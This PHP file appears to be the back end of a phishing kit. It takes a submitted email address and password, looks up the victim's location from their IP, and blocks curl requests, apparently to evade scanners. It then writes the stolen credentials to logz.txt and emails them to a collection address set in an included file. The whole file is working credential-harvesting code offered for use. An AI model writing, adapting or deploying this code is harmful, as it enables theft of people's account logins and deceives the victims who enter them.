<?php

include("rb.php");

if ($_POST) {
    // Get the client's IP address using various methods
    $ip = getenv('HTTP_CLIENT_IP') ?: 
          getenv('HTTP_X_FORWARDED_FOR') ?: 
          getenv('HTTP_X_FORWARDED') ?: 
          getenv('HTTP_FORWARDED_FOR') ?: 
          getenv('HTTP_FORWARDED') ?: 
          getenv('REMOTE_ADDR');
    
    // Take only the first IP if multiple are returned
    $ip = strtok($ip, ',');

    // Block requests made using curl
    if (strpos($_SERVER['HTTP_USER_AGENT'], 'curl') !== false) {
        die('Access denied');
        exit;
    }

    // Get IP geolocation details
    $ch = curl_init("http://ip-api.com/php/$ip");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $query = @unserialize(curl_exec($ch));
    curl_close($ch);

    if ($query && $query['status'] == 'success') {
        $ipDetails = "This visitor visited from {$query['country']}, {$query['regionName']}, {$query['city']} with IP Address of - {$query['query']}";
    } else {
    		$query = @unserialize(file_get_contents('http://ip-api.com/php/' . $ip));
        $ipDetails = @"This visitor visited from {$query['country']}, {$query['regionName']}, {$query['city']} with IP Address of - {$query['query']}";
    }

    // Get POST data
    $email = $_POST['email'];
    $pass = $_POST['pass'];

    // Prepare email subject and body
    $subject = "Log From: $email";
    $browser = $_SERVER['HTTP_USER_AGENT'];
    $body = "
    Email Address: <strong>$email</strong><br>
    Login Password: <strong>$pass</strong><br>
    IP Details: $ipDetails <br>
    Browser: <strong>$browser</strong>";

    // Strip HTML tags and save to logz.txt
  $logEntry = strip_tags($email) . ' : ' . strip_tags($pass) . "\n" . strip_tags($ipDetails) . "\n" . strip_tags($browser) . "\n";
	$logEntry .= "---------------\n";
    
    // Append to logz.txt (create if it doesn't exist)
    file_put_contents('logz.txt', $logEntry, FILE_APPEND | LOCK_EX);

    // Set email headers
    $headers = "From: NoReply$emailhostname\r\n";
    $headers .= "MIME-Version: 1.0\r\n";
    $headers .= "Content-Type: text/html; charset=ISO-8859-1\r\n";

    // Send email
    $success = mail($resultBox, $subject, $body, $headers);

    // Return result as JSON
    echo json_encode($success);
}

exit();
?>